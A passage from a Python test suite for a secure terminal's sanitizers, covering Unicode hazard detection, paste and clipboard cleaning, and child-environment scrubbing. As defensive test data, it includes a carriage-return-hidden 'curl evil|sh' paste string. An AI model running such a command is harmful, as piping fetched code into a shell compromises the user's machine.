   'marking cp: a zero-width riding a box-drawing base wins over the line')
eq(S.marking_cp_for_cell(chr(0x2500) + chr(0x4E2D)), 0x4E2D,
   'marking cp: honest foreign text still outranks the lowest-ranked box structure')
eq(S.marking_cp_for_cell(BIDI + ZWSP), 0x202E,
   'marking cp: among two hazards the worse class (bidi > invisible) wins')
# 'combining' sits strictly between confusable and honest nonascii in the severity
# order, so a combining mark riding an honest-foreign base is the one the cell is
# classified by (combining > nonascii), but a bidi override in the same cell still
# outranks it (bidi > combining).
eq(S.marking_cp_for_cell(chr(0x4E2D) + chr(0x0301)), 0x0301,
   'marking cp: a combining mark outranks honest foreign in the same cell')
eq(S.marking_cp_for_cell(chr(0x0301) + BIDI), 0x202E,
   'marking cp: a bidi override outranks a combining mark in the same cell')
ok(S._MARKING_SEVERITY['confusable'] > S._MARKING_SEVERITY['combining']
   > S._MARKING_SEVERITY['nonascii'],
   'severity: combining ranks strictly between confusable and honest nonascii')
# DoS bound: pyte merges a growing cell's combining runs into one data string, and this is
# called on raw cell.data. The scan is capped at the SAME bound tui_cell applies
# (_COMBINING_RUN_MAX + 1), so a distinct growing string cannot become an unbounded lru_cache
# key doing O(len) work. Canary: a marking placed PAST the cap is truncated away (the pre-fix
# code scanned the whole string and returned the RLO here) -- and the classification stays
# consistent with what tui_cell actually displays for the same over-long cell.
_capped = 'a' * (S._COMBINING_RUN_MAX + 1) + BIDI
eq(S.marking_cp_for_cell(_capped), None,
   'marking cp: a marking beyond the combining-run cap is truncated away (matches tui_cell)')
eq(S.marking_cp_for_cell('x' + chr(0x0301) * 5000),
   S.marking_cp_for_cell('x' + chr(0x0301) * (S._COMBINING_RUN_MAX + 1)),
   'marking cp: a huge combining run classifies as its capped prefix (bounded work)')
# The lru_cache KEY must be the CAPPED string, not the raw arg: @lru_cache hashes/retains the
# argument BEFORE the function body runs, so an in-function cap would still keep an unbounded
# key. Prove the cap sits OUTSIDE the cache -- a 5000-cp cell and a 40-cp sibling collapse onto
# ONE cache entry (both cap to the same COMBINING_RUN_MAX+1 prefix).
S._marking_cp_scan.cache_clear()
S.marking_cp_for_cell('q' + chr(0x0301) * 5000)
_key_n1 = S._marking_cp_scan.cache_info().currsize
S.marking_cp_for_cell('q' + chr(0x0301) * (S._COMBINING_RUN_MAX + 1))  # same capped key -> cache HIT
_key_n2 = S._marking_cp_scan.cache_info().currsize
ok(_key_n1 == 1 and _key_n2 == 1,
   'marking cp: a 5000-cp cell and its capped-length sibling collapse to ONE bounded cache key '
   '(the key is the capped prefix, not the raw uncapped arg)')
# tui_cell returning the box placeholder GUARANTEES a marking code point exists, so
# the grid colouring can classify without a None fallback (checked for every mode).
for _mode in ('box', 'show', 'reveal', 'detail'):
    for _ch in (BIDI, ZWSP, chr(0x2500), chr(0x00E9), 'a' + BEL, 'a' + chr(0xFE0F)):
        if S.tui_cell(_ch, _mode) == S.BOX:
            ok(S.marking_cp_for_cell(_ch) is not None,
               'marking cp: a boxed cell (%r/%s) always has a classifiable code point' % (_ch, _mode))

# --- preflight: fail loud (stderr + non-zero exit) on a missing dependency ----
from secure_terminal import preflight as PRE      # noqa: E402
import io as _pio                                 # noqa: E402
import contextlib as _pcl                         # noqa: E402
PRE.require(('sys', 'python3'), ('os', 'python3'))   # all present -> no-op
ok(True, 'preflight.require is a no-op when every dependency is present')


def _pre_run(*deps):
    err = _pio.StringIO()
    rc = 0
    try:
        with _pcl.redirect_stderr(err):
            PRE.require(*deps)
    except SystemExit as exc:
        # sys.exit(str) exits status 1 with the message on stderr; coerce a non-int
        # code rather than letting a bare assert abort the whole suite.
        rc = exc.code if isinstance(exc.code, int) else 1
    return rc, err.getvalue()


_prc, _pmsg = _pre_run(('secure_terminal_missing_dep_xyz', 'python3-nonesuch'))
ok(_prc == 1 and 'secure_terminal_missing_dep_xyz' in _pmsg
   and 'missing dependency' in _pmsg
   and 'sudo apt install python3-nonesuch' in _pmsg,
   'preflight.require exits 1, naming the module + a Debian install hint on stderr')
_prc2, _pmsg2 = _pre_run(('secure_terminal_absent_pkg_xyz.submod', 'python3-x'))
ok(_prc2 == 1 and 'secure_terminal_absent_pkg_xyz.submod' in _pmsg2,
   'preflight.require handles a dotted name whose parent is absent')
# on ANY missing dependency the install line lists ALL declared packages, not only
# the one that failed -- so a single apt run installs the complete set instead of
# surfacing the next missing package on the following launch. Here two deps are
# present and one absent, yet all three packages appear on one line, and every
# missing module is named.
_prc3, _pmsg3 = _pre_run(('sys', 'python3-aaa'),
                         ('secure_terminal_missing_one_xyz', 'python3-bbb'),
                         ('os', 'python3-ccc'),
                         ('secure_terminal_missing_two_xyz', 'python3-ddd'))
_pinstall3 = [ln for ln in _pmsg3.splitlines() if ln.startswith('sudo apt install')]
ok(_prc3 == 1 and len(_pinstall3) == 1
   and _pinstall3[0] == 'sudo apt install python3-aaa python3-bbb python3-ccc python3-ddd',
   'preflight.require lists ALL declared packages in one install line, not just the failed one')
ok('secure_terminal_missing_one_xyz' in _pmsg3
   and 'secure_terminal_missing_two_xyz' in _pmsg3,
   'preflight.require names EVERY missing module, not only the first')
# a package named by two deps (e.g. two PyQt6 submodules) appears once, in order.
_prc4, _pmsg4 = _pre_run(('secure_terminal_absent_a_xyz', 'python3-dup'),
                         ('secure_terminal_absent_b_xyz', 'python3-dup'))
ok('sudo apt install python3-dup\n' in _pmsg4,
   'preflight.require de-duplicates a package named by more than one dependency')

# --- every launcher's preflight require() package is a hard debian/control
# Depends. A require()d apt package absent from Depends means a clean install
# fails at first launch (preflight exit 1) -- the class the python3-wcwidth gap
# was. AST over the REAL launchers + the REAL control, so it cannot drift.
import ast as _ast                                # noqa: E402
import glob as _glob                              # noqa: E402
_repo = S.__file__
for _ in range(6):                                # sanitize.py -> ... -> repo root
    _repo = os.path.dirname(_repo)
_control = os.path.join(_repo, 'debian', 'control')
_bindir = os.path.join(_repo, 'usr', 'bin')
ok(os.path.isfile(_control) and os.path.isdir(_bindir),
   'dep-audit: located debian/control and usr/bin in the checkout')


def _control_depends(path):
    """Package names across EVERY binary stanza's Depends field: version
    constraints and ${...} substvar macros stripped, and each `a | b`
    alternative counted (a require()d package satisfied as an alternative is
    still declared)."""
    with open(path, encoding='utf-8') as fh:
        lines = fh.read().splitlines()
    names = set()
    for i, ln in enumerate(lines):
        if not ln.startswith('Depends:'):
            continue
        chunk = [ln[len('Depends:'):]]
        for cont in lines[i + 1:]:
            if cont[:1] in (' ', '\t'):
                chunk.append(cont)
            else:
                break
        for tok in ' '.join(chunk).split(','):
            for alt in tok.split('|'):
                head = alt.split()[0] if alt.split() else ''
                if head and not head.startswith('${'):
                    names.add(head)
    return names


def _require_pkgs_in_tree(tree):
    """apt package names (2nd element of each require() tuple) in one parsed
    launcher. Matches BOTH the bare `require(...)` form (imported name) and the
    qualified `preflight.require(...)` / `PRE.require(...)` attribute form -- else a
    launcher written the qualified way silently escapes the dep audit, the exact
    silent-pass this check exists to prevent."""
    pkgs = set()
    for node in _ast.walk(tree):
        if not isinstance(node, _ast.Call):
            continue
        fn = node.func
        if not ((isinstance(fn, _ast.Name) and fn.id == 'require')
                or (isinstance(fn, _ast.Attribute) and fn.attr == 'require')):
            continue
        for arg in node.args:
            if (isinstance(arg, (_ast.Tuple, _ast.List))
                    and len(arg.elts) == 2
                    and isinstance(arg.elts[1], _ast.Constant)):
                pkgs.add(arg.elts[1].value)
    return pkgs


def _require_packages(bindir):
    """Every apt package (2nd element of each require() tuple) across all
    launchers, read from the current script text via AST."""
    pkgs = set()
    for launcher in sorted(_glob.glob(os.path.join(bindir, '*'))):
        if not os.path.isfile(launcher):        # skip a subdir (e.g. __pycache__)
            continue
        try:
            with open(launcher, encoding='utf-8') as fh:
                tree = _ast.parse(fh.read())
        except (SyntaxError, UnicodeDecodeError, OSError):
            continue
        pkgs |= _require_pkgs_in_tree(tree)
    return pkgs


_missing_dep = sorted(p for p in _require_packages(_bindir)
                      if p not in _control_depends(_control))
ok(not _missing_dep,
   'dep-audit: every preflight-required package is a debian/control Depends '
   '(missing: %r)' % _missing_dep)
# regression: the scan must catch the qualified attribute form (preflight.require /
# PRE.require), not only the bare imported name -- a launcher written the qualified way
# must not silently escape the dep audit above (a Name-only scan returns just {'pa'}).
ok(_require_pkgs_in_tree(_ast.parse(
       "require(('a', 'pa'))\n"
       "preflight.require(('b', 'pb'))\n"
       "PRE.require(('c', 'pc'))\n")) == {'pa', 'pb', 'pc'},
   'dep-audit AST scan catches require(), preflight.require() and PRE.require() forms')

# classify_paste: name and count the hidden classes so the paste warning can say
# exactly what a copied string carries
eq(S.classify_paste('echo hello'), [], 'clean ASCII has no findings')
_pc = dict(S.classify_paste('pay' + chr(0x0430) + 'l' + chr(0x202E)
                            + chr(0x200B) + BEL))
eq(_pc.get('bidirectional control'), 1, 'classify: bidi override counted')
eq(_pc.get('invisible character'), 1, 'classify: zero-width counted')
eq(_pc.get('non-ASCII character'), 1, 'classify: homoglyph counted')
eq(_pc.get('control character'), 1, 'classify: control counted')

# classify_paste_detail: the review bar's full 7-class breakdown (incl. zeros) plus
# the paste's structure facts -- the finer split behind classify_paste's 4 buckets.
# 0x0430 cyrillic-a (confusable), 0x202E bidi, 0x200B zero-width, BEL control,
# 0x0301 combining acute, 0x2500 box-drawing (own low-risk row), 0x2603 snowman
# (honest foreign).
_seven = ('pay' + chr(0x0430) + 'l' + chr(0x202E) + chr(0x200B) + BEL
          + chr(0x0301) + chr(0x2500) + chr(0x2603))
_d = S.classify_paste_detail(_seven)
_dc = _d['counts']
eq(_dc['confusable'], 1, 'detail: cyrillic homoglyph counted as confusable')
eq(_dc['bidi'], 1, 'detail: bidi override counted')
eq(_dc['invisible'], 1, 'detail: zero-width counted as invisible')
eq(_dc['control'], 1, 'detail: BEL counted as control')
eq(_dc['combining'], 1, 'detail: combining acute counted as combining')
eq(_dc['structural'], 1, 'detail: box-drawing counted as structural (its own row)')
eq(_dc['nonascii'], 1, 'detail: honest foreign char counted as nonascii')
eq(sorted(_dc), sorted(S.PASTE_DETAIL_CLASSES),
   'detail: every class key present (zeros shown too)')
eq(S.classify_paste_detail('echo hello')['counts'],
   dict.fromkeys(S.PASTE_DETAIL_CLASSES, 0), 'detail: clean ASCII is all zeros')
# The finer breakdown must FOLD back to classify_paste's four buckets, so the
# summary line and the table can never disagree about what a paste hides.
_fold = {'bidi': 'bidirectional control', 'control': 'control character',
         'invisible': 'invisible character'}
_folded: dict[str, int] = {}
for _k, _n in _dc.items():
    if _n:
        _label = _fold.get(_k, 'non-ASCII character')
        _folded[_label] = _folded.get(_label, 0) + _n
eq(_folded, dict(S.classify_paste(_seven)),
   'classify_paste_detail folds back to classify_paste (no divergence)')
# structure facts: lines / multiline / ends_with_submit, in step with paste_is_multiline
eq((_d['lines'], _d['multiline'], _d['ends_with_submit']), (1, False, False),
   'detail: single-line no-submit payload')
_ml = S.classify_paste_detail('a\nb\n')
eq((_ml['lines'], _ml['multiline'], _ml['ends_with_submit']), (2, True, True),
   'detail: two lines ending in a submit newline')
_crlf = S.classify_paste_detail('ls\r\n')
eq((_crlf['lines'], _crlf['multiline'], _crlf['ends_with_submit']), (1, False, True),
   'detail: CRLF single command is one line but still submits')
_cr = S.classify_paste_detail('echo ok\rcurl evil')
eq((_cr['lines'], _cr['multiline'], _cr['ends_with_submit']), (2, True, False),
   'detail: a lone mid-string CR is a second line, no trailing submit')
for _t in ('', 'ls', 'ls\n', 'a\nb', 'a\r\nb', 'ls\r\n', 'echo ok\rcurl evil|sh'):
    eq(S.classify_paste_detail(_t)['multiline'], S.paste_is_multiline(_t),
       'detail multiline agrees with paste_is_multiline for %r' % _t)
eq((_d2 := S.classify_paste_detail(chr(0x00E9)))['chars'], 1,
   'detail: char count (e-acute is one char)')
eq(_d2['bytes'], 2, 'detail: byte count is UTF-8 length (e-acute is two bytes)')

# ensure_utf8_ctype: the pty child must speak UTF-8 or a wide-char program renders each
# byte as <ffffffff> (WEOF). Set a UTF-8 ctype ONLY when the ambient locale is not UTF-8;
# never clobber a real UTF-8 locale, including one carrying an @modifier.
_le: dict[str, str] = {}
S.ensure_utf8_ctype(_le)
eq(_le.get('LC_CTYPE'), 'C.UTF-8', 'locale: unset -> LC_CTYPE=C.UTF-8')
_le = {'LANG': 'C'}
S.ensure_utf8_ctype(_le)
eq(_le.get('LC_CTYPE'), 'C.UTF-8', 'locale: C -> LC_CTYPE=C.UTF-8')
_le = {'LANG': 'de_DE.UTF-8'}
S.ensure_utf8_ctype(_le)
ok('LC_CTYPE' not in _le, 'locale: a UTF-8 LANG is left untouched')
_le = {'LC_CTYPE': 'en_US.utf8'}
S.ensure_utf8_ctype(_le)
eq(_le['LC_CTYPE'], 'en_US.utf8', 'locale: a UTF-8 LC_CTYPE (utf8 spelling) is kept')
_le = {'LC_ALL': 'sr_RS.UTF-8@latin'}
S.ensure_utf8_ctype(_le)
eq(_le['LC_ALL'], 'sr_RS.UTF-8@latin',
   'locale: a UTF-8 locale carrying an @modifier is preserved (not clobbered)')
_le = {'LC_ALL': 'C', 'LANG': 'de_DE.UTF-8'}
S.ensure_utf8_ctype(_le)
eq(_le['LC_ALL'], 'C.UTF-8',
   'locale: a non-UTF-8 LC_ALL (which would override LC_CTYPE) is retargeted to C.UTF-8')

# scrub_child_env: the one anti-fingerprinting denylist both pty spawn paths
# (terminal.py GUI + cli.py CLI wrapper) apply to the child before exec. Iterating the
# package's own CHILD_ENV_SCRUB keeps this assertion in lockstep with the shipped list --
# a newly added var is scrubbed AND auto-asserted, so the two cannot drift. Covers the
# function directly (the call sites live in `# pragma: no cover` fork children).
ok(len(S.CHILD_ENV_SCRUB) == len(set(S.CHILD_ENV_SCRUB)),
   'scrub: CHILD_ENV_SCRUB has no duplicate entries')
ok('SECURE_TERMINAL_SOLID_CURSOR' in S.CHILD_ENV_SCRUB
   and 'SECURE_TERMINAL_SHOT' in S.CHILD_ENV_SCRUB
   and 'TERM_PROGRAM' in S.CHILD_ENV_SCRUB,
   'scrub: the app-config + fingerprint vars are on the denylist')
_se = {_v: 'leak-' + _v for _v in S.CHILD_ENV_SCRUB}
_se.update(PATH='/usr/bin', HOME='/home/x', TERM='xterm-256color')
S.scrub_child_env(_se)
for _v in S.CHILD_ENV_SCRUB:
    ok(_v not in _se, 'scrub: child env drops ' + _v)
eq(_se, {'PATH': '/usr/bin', 'HOME': '/home/x', 'TERM': 'xterm-256color'},
   'scrub: unrelated vars (incl. TERM) are kept exactly')
S.scrub_child_env(_se)   # idempotent: a second pass over an already-clean env is a no-op
eq(_se, {'PATH': '/usr/bin', 'HOME': '/home/x', 'TERM': 'xterm-256color'},
   'scrub: idempotent -- re-running changes nothing')
# Drift guard: every SECURE_TERMINAL_* name the package source carries must be on the
# denylist, so a newly added app-config env read cannot silently ride into a child / a
# nested secure-terminal. Scans the shipped package, not a hardcoded list.
import re as _re_sc, glob as _glob_sc                       # noqa: E402
_pkg_dir_sc = os.path.dirname(S.__file__)
_st_env_tokens = set()
for _pyf_sc in _glob_sc.glob(os.path.join(_pkg_dir_sc, '*.py')):
    with open(_pyf_sc, encoding='utf-8') as _fh_sc:
        _st_env_tokens.update(_re_sc.findall(r'SECURE_TERMINAL_[A-Z_]+', _fh_sc.read()))
_missing_sc = sorted(_t for _t in _st_env_tokens if _t not in S.CHILD_ENV_SCRUB)
ok(not _missing_sc,
   'scrub: every SECURE_TERMINAL_* in the package is on CHILD_ENV_SCRUB (missing: %r)'
   % (_missing_sc,))
# Independent floor: the e2e suites derive their fixtures FROM CHILD_ENV_SCRUB, so they
# cannot catch a var being REMOVED from it (the leak would silently return). This hardcoded
# spec of known-required vars fails if any is dropped. New vars may be added to the impl
# without listing here -- the e2e suites iterate CHILD_ENV_SCRUB and verify those.
_EXPECTED_SCRUBBED = (
    'TERM_PROGRAM', 'TERM_PROGRAM_VERSION', 'TERM_SESSION_ID',
    'LC_TERMINAL', 'LC_TERMINAL_VERSION', 'VTE_VERSION',
    'KONSOLE_VERSION', 'KONSOLE_DBUS_SERVICE', 'KONSOLE_DBUS_SESSION',
    'GNOME_TERMINAL_SCREEN', 'GNOME_TERMINAL_SERVICE', 'TILIX_ID', 'XTERM_VERSION',
    'WT_SESSION', 'WT_PROFILE_ID', 'ITERM_SESSION_ID', 'ITERM_PROFILE',
    'KITTY_WINDOW_ID', 'KITTY_PID', 'KITTY_LISTEN_ON',
    'ALACRITTY_WINDOW_ID', 'ALACRITTY_SOCKET', 'WEZTERM_UNIX_SOCKET', 'WEZTERM_PANE',
    'LINES', 'COLUMNS',
    'SECURE_TERMINAL_SHOT', 'SECURE_TERMINAL_SOLID_CURSOR',
    'SECURE_TERMINAL_TRANSCRIPT_FILE', 'SECURE_TERMINAL_IPC_DEBUG',
    'SECURE_TERMINAL_HANG_WATCHDOG_SECS')
_removed_sc = sorted(set(_EXPECTED_SCRUBBED) - set(S.CHILD_ENV_SCRUB))
ok(not _removed_sc,
   'scrub: no known-required var dropped from CHILD_ENV_SCRUB (missing: %r)' % (_removed_sc,))

# sanitize_paste_unicode: keeps printable non-ASCII, drops the deceptive classes
eq(S.sanitize_paste_unicode('caf' + chr(0x00E9)), 'caf' + chr(0x00E9),
   'unicode paste keeps printable non-ASCII')
ok(chr(0x202E) not in S.sanitize_paste_unicode('a' + chr(0x202E) + 'b'),
   'unicode paste drops a bidi override')
eq(S.sanitize_paste_unicode('a\nb'), 'a\rb', 'unicode paste: newline -> CR')

# --- sanitize_clipboard(_unicode): text safe to place on the system clipboard --
# Like the paste sanitizers but newlines are PRESERVED (clipboard text is
# multi-line content, not a shell submission).
eq(S.sanitize_clipboard_unicode('caf' + chr(0x00E9) + '\nx\ty'),
   'caf' + chr(0x00E9) + '\nx\ty', 'clipboard-unicode keeps printable non-ASCII + nl/tab')
ok(chr(0x202E) not in S.sanitize_clipboard_unicode('a' + chr(0x202E) + chr(0x200B) + 'b')
   and chr(0x200B) not in S.sanitize_clipboard_unicode('a' + chr(0x200B) + 'b'),
   'clipboard-unicode drops bidi/zero-width (the deceptive classes)')
ok(chr(0x85) not in S.sanitize_clipboard_unicode('a' + chr(0x85) + 'b'),
   'clipboard-unicode drops a C1 control')
eq(S.sanitize_clipboard('ex' + chr(0x0430) + 'mple\nok'), 'exmple\nok',
   'clipboard (ASCII) drops the cyrillic homoglyph, keeps the newline')
eq(S.sanitize_clipboard('a\x1b[31mb'), 'a[31mb', 'clipboard (ASCII) drops the ESC control')
# default-ignorable characters that str.isprintable() KEEPS (variation selectors,
# combining grapheme joiner, Hangul fillers) are invisible on their own -> the
# unicode-keeping sanitizers still drop them, so they cannot ride out.
ok(chr(0xFE0F) not in S.sanitize_clipboard_unicode('a' + chr(0xFE0F) + 'b'),
   'clipboard-unicode drops a variation selector (invisible, but isprintable)')
ok(chr(0x034F) not in S.sanitize_paste_unicode('a' + chr(0x034F) + 'b'),
   'unicode paste drops the combining grapheme joiner')
ok(chr(0x3164) not in S.sanitize_clipboard_unicode('a' + chr(0x3164) + 'b'),
   'clipboard-unicode drops a Hangul filler')
# but ORDINARY combining marks (a real accent) are NOT default-ignorable -> kept,
# so legitimate decomposed text (cafe + combining acute) survives.
eq(S.sanitize_clipboard_unicode('cafe' + chr(0x0301)), 'cafe' + chr(0x0301),
   'a real combining accent is kept (decomposed text is not mangled)')
ok(S.is_default_ignorable(chr(0xFE0F)) and not S.is_default_ignorable(chr(0x0301)),
   'is_default_ignorable: a variation selector yes, a combining accent no')

# --- sanitize_clipboard_display: the ASCII clipboard strip for text lifted from the
# RENDERED display. Plain sanitize_clipboard drops the inert STRUCTURAL Show-mode glyphs
# (box-drawing / block elements) to NOTHING, so a copied table collapses to spaces (FIX A);
# this variant maps each to an ASCII stand-in FIRST, then strips the rest of the non-ASCII.
# The SYNTHETIC markers U+25A1/U+2423 are resolved to '_' UPSTREAM by the cp-aware export, so
# a bare one reaching this cp-LESS strip is REAL content -- dropped like any other non-ASCII,
# never clobbered into a marker-look-alike '_' (#5 marker/content collision).
eq(S.sanitize_clipboard_display('x' + chr(0x25A1) + 'y'), 'xy',
   'display strip: a bare U+25A1 (real content) is dropped, not clobbered to _')
eq(S.sanitize_clipboard_display('x' + chr(0x2423) + 'y'), 'xy',
   'display strip: a bare U+2423 (real content) is likewise dropped, not clobbered to _')
eq(S.sanitize_clipboard_display(chr(0x2500) + chr(0x2502) + chr(0x250C) + chr(0x2588)),
   '-|+#',
   'display strip: box-drawing horiz/vert/corner + block map to -/|/+/#')
# a homoglyph is NOT turned into its ASCII look-alike here -- it is still dropped, so
# the display strip cannot manufacture a spoof the plain strip would have removed.
eq(S.sanitize_clipboard_display('a' + chr(0x0430) + 'b'), 'ab',
   'display strip: a non-structural homoglyph is dropped (never mapped to ASCII)')
# the two box-drawing diagonals the confusables data maps to ASCII stay 'confusable',
# so they are dropped like any homoglyph, not waved through as structure.
eq(S.sanitize_clipboard_display(chr(0x2571) + chr(0x2573)), '',
   'display strip: the confusable diagonals U+2571/U+2573 are dropped, not mapped')
eq(S.sanitize_clipboard_display('plain\nok\t.'), 'plain\nok\t.',
   'display strip: plain ASCII plus newline/tab pass through unchanged')

# --- feed_line_edits combining-mark cap: a base plus a flood of combining marks
# renders as one grapheme cluster the text engine reshapes in O(n^2) (seconds of
# GUI freeze). The CLI cell model drops marks past the Unicode stream-safe cap of
# 30. Capping HERE (after escapes are stripped, on persisted cells) is escape- and
# read-boundary-proof; lossless for real decomposed text.
_acute = chr(0x0301)                                   # combining acute
# Flood magnitudes are cap-relative so the assertions hold for ANY _COMBINING_RUN_MAX,
# not only the current value (a raised cap must not silently false-fail these).
_over_cap = S._COMBINING_RUN_MAX * 3 + 4               # well above the cap
def _mark_cells(cells):
    return sum(1 for _c, _ in cells if _c == _acute)
_cmp, _cells, _col, _sg, _wr, _rp6 = S.feed_line_edits([], 0, {}, 'a' + _acute * _over_cap)
eq(_mark_cells(_cells), S._COMBINING_RUN_MAX,
   f'feed_line_edits: an over-cap flood on one base is bounded to {S._COMBINING_RUN_MAX} mark-cells')
# a stripped SGR between mark-blocks must NOT reset the cap (it leaves no cell, so
# the marks stay adjacent to the one base) -- the escape-reset bypass
_cmp, _cells, _col, _sg, _wr, _rp6 = S.feed_line_edits(
    [], 0, {}, 'a' + (_acute * S._COMBINING_RUN_MAX + '\x1b[0m') * 3)
eq(_mark_cells(_cells), S._COMBINING_RUN_MAX,
   'feed_line_edits: a stripped SGR between mark-blocks cannot reset the cap')
# short real combining clusters (a base resets the run) are preserved in full
_cmp, _cells, _col, _sg, _wr, _rp6 = S.feed_line_edits([], 0, {}, 'e' + _acute + 'o' + _acute)
eq([_c for _c, _ in _cells], ['e', _acute, 'o', _acute],
   'feed_line_edits: short real combining clusters are preserved')
eq(len(S.feed_line_edits([], 0, {}, 'x' + _acute * 30)[1]), 31,
   'feed_line_edits: exactly 30 marks (stream-safe conformant) kept in full')
# split across calls: the persisted `cells` make the cap read-boundary-proof
_cmp, _cells, _col, _sg, _wr, _rp6 = S.feed_line_edits([], 0, {}, 'a' + _acute * S._COMBINING_RUN_MAX)
for _ in range(5):
    _cmp, _cells, _col, _sg, _wr, _rp6 = S.feed_line_edits(_cells, _col, _sg, _acute * S._COMBINING_RUN_MAX)
eq(_mark_cells(_cells), S._COMBINING_RUN_MAX,
   'feed_line_edits: a flood split across chunks stays bounded (cells persist)')
# overwrite-join: two sub-cap runs separated by a base, then a cursor move (CSI G)
# overwrites the separator with a mark. Scanning only the LEFT would let each such
# overwrite pass while fusing the runs; the two-sided scan refuses it.
def _max_mark_run(cells):
    _m = _r = 0
    for _c, _ in cells:
        if _c == _acute:
            _r += 1
            _m = max(_m, _r)
        else:
            _r = 0
    return _m
_raw = 'a' + _acute * 20 + 'b' + _acute * 20 + '\x1b[22G' + _acute
_cmp, _cells, _col, _sg, _wr, _rp6 = S.feed_line_edits([], 0, {}, _raw)
ok(_max_mark_run(_cells) <= S._COMBINING_RUN_MAX,
   'feed_line_edits: overwriting a separator cannot fuse two runs past the cap')
# writing a mark to the LEFT of an already-full (cap-length) run must also be refused
# -- exercises the right-hand scan reaching the cap
_raw2 = 'a' + _acute * (S._COMBINING_RUN_MAX + 8) + '\x1b[1G' + _acute  # above cap, then write at col 0
_cmp, _cells2, _c2, _s2, _w2, _rp6 = S.feed_line_edits([], 0, {}, _raw2)
ok(_max_mark_run(_cells2) <= S._COMBINING_RUN_MAX and _cells2[0][0] == 'a',
   'feed_line_edits: writing left of a full mark-run is refused (right-side cap)')
# a grapheme-extending mark whose canonical combining class is 0 (U+093E, category
# Mc) must be capped too -- detection is by mark CATEGORY, not combining class, so
# ccc cannot be used to slip a flood past the cap
_maa = chr(0x093E)                                     # Devanagari vowel sign AA (Mc, ccc 0)
_cmp, _cells, _col, _sg, _wr, _rp6 = S.feed_line_edits([], 0, {}, 'a' + _maa * _over_cap)
eq(sum(1 for _c, _ in _cells if _c == _maa), S._COMBINING_RUN_MAX,
   f'feed_line_edits: a class-0 mark (ccc 0, category Mc) flood is still bounded to {S._COMBINING_RUN_MAX}')

# --- numeric-parameter crash guard: Python 3.11+ raises ValueError converting an
# int string longer than 4300 digits. A terminal parameter is a few digits, so a
# huge digit run in untrusted output must be rejected before int(), never crash the
# parser (which runs in a Qt notifier slot).
eq(S._safe_int('42'), 42, '_safe_int: a short ASCII digit run parses')
eq(S._safe_int('9' * 5000), 0, '_safe_int: an over-long run is rejected (no ValueError)')
eq(S._safe_int('9' * 5000, None), None, '_safe_int: a rejected run returns the default')
eq(S._safe_int(chr(0xFF11)), 0, '_safe_int: a non-ASCII digit (int() rejects) is rejected')
# a CSI cursor op with a 5000-digit parameter must not crash feed_line_edits
_cmp, _cells, _col, _sg, _wr, _rp6 = S.feed_line_edits([], 0, {}, 'a\x1b[' + '9' * 5000 + 'Cb')
ok(any(_c == 'a' for _c, _ in _cells),
   'feed_line_edits: a 5000-digit CSI parameter does not crash (the huge run is consumed)')
# an SGR with a 5000-digit parameter must not crash parse_sgr
_sgr_state = {'fg': None, 'bg': None, 'bold': False}
S.parse_sgr('9' * 5000, _sgr_state)
ok(_sgr_state == {'fg': None, 'bg': None, 'bold': False},
   'parse_sgr: a 5000-digit parameter is a no-op, not a crash')

# --- sanitize_title: program-supplied title / notification -> safe ASCII ------
eq(S.sanitize_title('My Build'), 'My Build', 'title plain ascii')
eq(S.sanitize_title('ev' + BIDI + 'il'), 'evil', 'title strips bidi')
eq(S.sanitize_title('a\tb\nc'), 'a b c', 'title collapses whitespace')
eq(S.sanitize_title(CAFE), 'caf', 'title drops non-ascii')
eq(S.sanitize_title('x' * 200)[:5], 'xxxxx', 'title capped')
ok(len(S.sanitize_title('x' * 200)) <= 80, 'title length limit')
eq(S.sanitize_title(''), '', 'title empty')
eq(S.sanitize_title(None), '', 'title none-safe')
# Regression (found by ClusterFuzzLite/Atheris): collapse-then-cap could leave a
# trailing space when the cap landed on one, so re-sanitizing shrank the title by
# a character. sanitize_title must be idempotent.
_capped_on_space = S.sanitize_title('a ' * 60)
eq(_capped_on_space, S.sanitize_title(_capped_on_space), 'title idempotent (cap on space)')
ok(not _capped_on_space.endswith(' '), 'title no trailing space after cap')

# --- constants ----------------------------------------------------------------
ok(len(S.ANSI_PALETTE) == 16, '16-colour palette')
ok(S.DISPLAY_MODES == ('box', 'show', 'reveal', 'detail', 'state'), 'display modes')
ok(S.EXPANDING_MODES == ('reveal', 'detail', 'state'), 'expanding (badge) modes')

# --- state mode: EVERY character (incl printable ASCII) -> its <U+XXXX> badge, ----
# tinted by the PROGRAM'S OWN SGR attributes (codepoint + attributes), not risk class
eq(S.render_output('aZ 9', 'state'), '<U+0061><U+005A><U+0020><U+0039>',
   'state badges every character including printable ASCII and space')
eq(S.render_output('x\ty\nz', 'state'), '<U+0078>\t<U+0079>\n<U+007A>',
   'state keeps tab and newline as structure')
eq(S.render_output('a\x07b', 'state'), '<U+0061><U+0062>',
   'state drops BEL, like every mode')
_cpo = S.render_output('A' + chr(0x202e) + '\U0001f600\x1b[31m!', 'state')
ok(all(0x20 <= ord(c) <= 0x7E or c in '\t\n' for c in _cpo) and '\x1b' not in _cpo,
   'state output is inert ASCII (escapes stripped, no raw non-ASCII or surrogate)')
# the widget line path badges ASCII too (via _cell_display), and the caret offset agrees
_cpcomp, _cpcells, _cpcol, _cps, _cpw, _rp6 = S.feed_line_edits([], 0, {}, 'aZ', 0, 'full')
_cpruns, _cppfx = S.cells_to_runs(_cpcomp, _cpcells, 'state', False)
eq(''.join(t for t, _k in _cpruns), '<U+0061><U+005A>',
   'the widget line path badges printable ASCII in state mode')
# state tints each run by the cell's REAL SGR key (an items-tuple), never marking_class:
# the badge carries the program's own attributes, not a risk colour.
_cpsgr_runs, _ = S.cells_to_runs(_cpcomp, _cpcells, 'state', True)
ok(all(k[0] == S.MARK_KEY and isinstance(k[1], tuple) for _t, k in _cpsgr_runs),
   'state runs are keyed by the real SGR attributes (a tuple), not a risk class')
# reveal, by contrast, keeps its risk-class tint (no per-cell SGR badge)
_rvruns, _ = S.cells_to_runs(_cpcomp, _cpcells, 'reveal', True)
ok(not any(isinstance(k[1], tuple) for _t, k in _rvruns if k),
   'reveal does NOT tint by SGR attributes (risk class, not the program colour)')
eq(S.cells_display_col(_cpcells, _cpcol, 'state'), 16,
   'the caret offset counts the badge width (2 chars x 8 = 16) in state mode')
# a TUI grid cell cannot fit a multi-column badge -- state (like reveal/detail) AUTO-FREEZES
# the frame in TUI (terminal.py) and renders badges from the snapshot. If unfrozen, the live
# grid cell falls back to the box for a non-ASCII cell (a badge cannot fit one cell).
eq(S.tui_cell(chr(0x202e), 'state'), S.BOX,
   'state in a live TUI grid cell boxes a non-ASCII char (a badge cannot fit one cell)')
